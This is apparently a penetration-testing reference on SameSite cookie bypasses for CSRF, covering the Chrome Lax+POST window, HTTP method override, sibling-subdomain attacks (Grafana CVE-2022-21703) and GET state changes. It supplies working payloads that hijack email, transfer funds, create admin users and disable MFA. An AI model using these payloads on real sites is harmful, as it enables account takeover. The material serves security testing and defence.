# SameSite Cookie Bypass Techniques

| SameSite Value | When Cookie is Sent |
|---|---|
| None | All cross-site requests |
| Lax | Top-level GET navigations only |
| Strict | Same-site requests only |

Chrome 80+ treats cookies without explicit SameSite attribute as `Lax` by default. Insufficient on its own due to bypass techniques documented here.

**Severity:** P2 (CSRF)

---

## Indicators

- Session cookies lack explicit `SameSite` attribute (rely on browser default Lax)
- No anti-CSRF tokens on state-changing endpoints
- GET endpoints perform state changes (link/unlink, enable/disable, delete)
- Application supports OAuth/SSO auto-login flows
- GET-based logout endpoint
- Framework has HTTP method override enabled (Symfony, Rails, Laravel, Express.js, etc.)
- Server accepts `application/x-www-form-urlencoded` where JSON is expected

---

## Variant 1: Chrome Lax+POST 2-Minute Exception (Logout + OAuth Chain)

Chrome implements "Lax+POST" exception: cookies set within last 2 minutes treated as `SameSite=None` for top-level POST navigations. Only applies to cookies **without** explicit `SameSite` attribute (not `SameSite=Lax` set explicitly).

**Method 1: Logout CSRF + OAuth re-login (most reliable)**

```html
<script>
// Step 1: Logout the victim (GET navigation — Lax cookies sent, logout executes)
var logout = window.open('https://target.example.com/logout');

setTimeout(function() {
  // Step 2: Force re-login via OAuth (auto-login, minimal interaction needed)
  logout.location = 'https://target.example.com/login/oauth/provider';

  setTimeout(function() {
    // Step 3: CSRF within 2-minute window (new session cookie < 2 min old)
    var form = document.createElement('form');
    form.method = 'POST';
    form.action = 'https://target.example.com/api/change-email';
    form.innerHTML = '<input name="email" value="attacker@evil.com">';
    document.body.appendChild(form);
    form.submit();
  }, 5000);
}, 3000);
</script>
```

**Method 3: New session endpoint**

```html
<script>
window.open('https://target.example.com/user/new_session');

setTimeout(function() {
  var form = document.createElement('form');
  form.method = 'POST';
  form.action = 'https://target.example.com/account/change-email';
  var input = document.createElement('input');
  input.name = 'email';
  input.value = 'attacker@evil.com';
  form.appendChild(input);
  document.body.appendChild(form);
  form.submit();
}, 3000);
</script>
```

### Reconnaissance

```bash
# Key conditions to check:
# 1. Are session cookies set without explicit SameSite attribute?
# 2. Does the application use GET-based logout? (enables Logout CSRF)
# 3. Does the application support OAuth/SSO login? (enables auto re-login)
# 4. Is there an endpoint that forces new session (/user/new_session, /refresh-session)?
# 5. Is there no CSRF token on target POST endpoints?
```

### Limitations

- Only applies to cookies without explicit `SameSite` attribute
- `window.open()` may be blocked by popup blockers
- 2-minute window requires timing attack correctly

---

## Variant 2: SameSite Lax Bypass via HTTP Method Override (_method=POST)

`SameSite=Lax` allows cookies on cross-site GET navigations but blocks POST. Many frameworks support HTTP method override: GET request with `?_method=POST` in query string is routed to POST handler server-side.

### Framework Compatibility

| Framework | Query/Form Parameter | Header |
|---|---|---|
| Symfony | `_method` | `X-HTTP-Method-Override` |
| Rails | `_method` | `X-HTTP-Method-Override` |
| Laravel | `_method` | `X-HTTP-Method-Override` |
| Express.js | `_method` (via `method-override` middleware) | `X-HTTP-Method-Override` |
| Phoenix | `_method` | `X-HTTP-Method-Override` |

**Technique 1: Direct GET navigation with `_method=POST`**

```html
<script>
  document.location = "https://target.example.com/transfer?amount=1000&recipient=attacker&_method=POST";
</script>
```

### Reconnaissance

```bash
# 1. Identify framework (response headers, error pages, file extensions, cookies)
# 2. Send GET request with ?_method=POST to state-changing endpoints
# 3. Try _method=DELETE, _method=PATCH for resource deletion/modification endpoints
# 4. Confirm no CSRF token is required
```

### Limitations

- Only works when target framework has method override enabled (often on by default)
- `X-HTTP-Method-Override` header cannot be set cross-site — not useful for CSRF
- SameSite=Strict blocks all cross-site requests

---

## Variant 3: Same-Site Sibling Subdomain Attack (Grafana CVE-2022-21703)

`SameSite=Lax` (and `SameSite=Strict`) only restricts **cross-site** requests. "Same-site" = same registrable domain (eTLD+1). If attacker controls or finds XSS on any subdomain of same registrable domain, requests from that subdomain are treated as same-site.

Grafana relied on `SameSite=Lax` cookies and Content-Type validation as CSRF defense. Both bypassed:
1. Sibling subdomain XSS made requests same-site
2. Go's JSON decoder ignores trailing `=`, so JSON body sent as `application/x-www-form-urlencoded` was accepted as valid JSON

**CVE:** CVE-2022-21703 — Fixed in Grafana 7.5.15, 8.3.5, 8.4.2 (February 2022)

```html
<!-- Hosted on attacker.example.com (same site as grafana.example.com) -->
<script>
fetch('https://grafana.example.com/api/admin/users', {
  method: 'POST',
  mode: 'no-cors',
  credentials: 'include',
  headers: {
    'Content-Type': 'application/x-www-form-urlencoded'
  },
  body: '{"name":"attacker","email":"evil@example.com","login":"attacker","password":"P@ssw0rd!","OrgId":1,"role":"Admin"}'
});
</script>
```

`=` appended by form encoding is ignored by Go's JSON decoder.

### Reconnaissance

```bash
# Check Grafana version
curl -s https://target.example.com/api/health | jq '.version'

# Identify same-site domains
# Any subdomain sharing the same eTLD+1 as the target is same-site
```

---

## Variant 4: Brave Browser Split View SameSite=Strict Bypass (CVE-2025-48980)

In Brave Browser's split view, when user right-clicks link and selects "Open Link in Split View," `Sec-Fetch-Site: cross-site` header is absent. Without this header, browser treats request as same-site and includes `SameSite=Strict` cookies.

**CVE:** CVE-2025-48980

Defeats `SameSite=Strict` — strongest SameSite protection. Applications relying solely on `SameSite=Strict` without anti-CSRF tokens are vulnerable.

### Detection Signal

Check `Sec-Fetch-Site` header on requests initiated via split view. Its absence on what should be cross-site request indicates browser-level SameSite bypass.

### Limitations

- Requires victim to be using Brave Browser
- Requires victim to use "Open Link in Split View" right-click option

---

## Variant 5: GET-Based State Changes with SameSite=Lax Cookies

`SameSite=Lax` explicitly allows cookies on cross-site top-level GET navigations. Any endpoint performing state change on GET request — with no CSRF token — is directly exploitable. No bypass needed.

**Simple link / navigation:**

```html
<script>
  document.location = 'https://target.example.com/account/disable-mfa';
</script>
```

**Image tag (no user interaction):**

```html
<img src="https://target.example.com/users/unlink-account/12345" style="display:none">
```

### Common Target Endpoint Patterns

- Account linking/unlinking: `/users/link-google/{id}`, `/users/GoogleDisable/{id}`
- Enable/disable actions: `/account/disable-mfa`, `/settings/2fa/disable`
- Delete/remove actions: `/api/connections/{id}/delete`
- Integration connect/disconnect endpoints

---

## Validation

```bash
# Check Set-Cookie response headers for SameSite attribute
curl -sI https://target.example.com/login | grep -i 'set-cookie'

# Missing SameSite attribute = browser default Lax (Lax+POST exception applies)
# SameSite=Lax = Lax without exception
# SameSite=Strict = blocks all cross-site (but see CVE-2025-48980)
# SameSite=None; Secure = no SameSite restriction
```

---

## Key Takeaways

1. **SameSite=Lax is not complete CSRF defense.** Bypassed by: Lax+POST 2-minute exception, HTTP method override, GET-based state changes, same-site sibling subdomain attacks, browser-specific bugs.
2. **SameSite=Strict is stronger but not absolute.** Browser-specific features (CVE-2025-48980) can bypass it; same-site attacks unaffected.
3. **Chrome Lax+POST exception is by design.** Applications must set `SameSite=Lax` explicitly to avoid 2-minute window.
4. **"Same-site" ≠ "same-origin."** XSS on `attacker.example.com` enables CSRF against `api.example.com` regardless of SameSite value.
5. **HTTP method override breaks GET/POST SameSite distinction.** Any framework with method override enabled is vulnerable when application relies solely on SameSite=Lax.
6. **GET endpoints that change state always CSRF-vulnerable under Lax.**
7. **Correct defense requires BOTH SameSite cookies AND anti-CSRF tokens.**
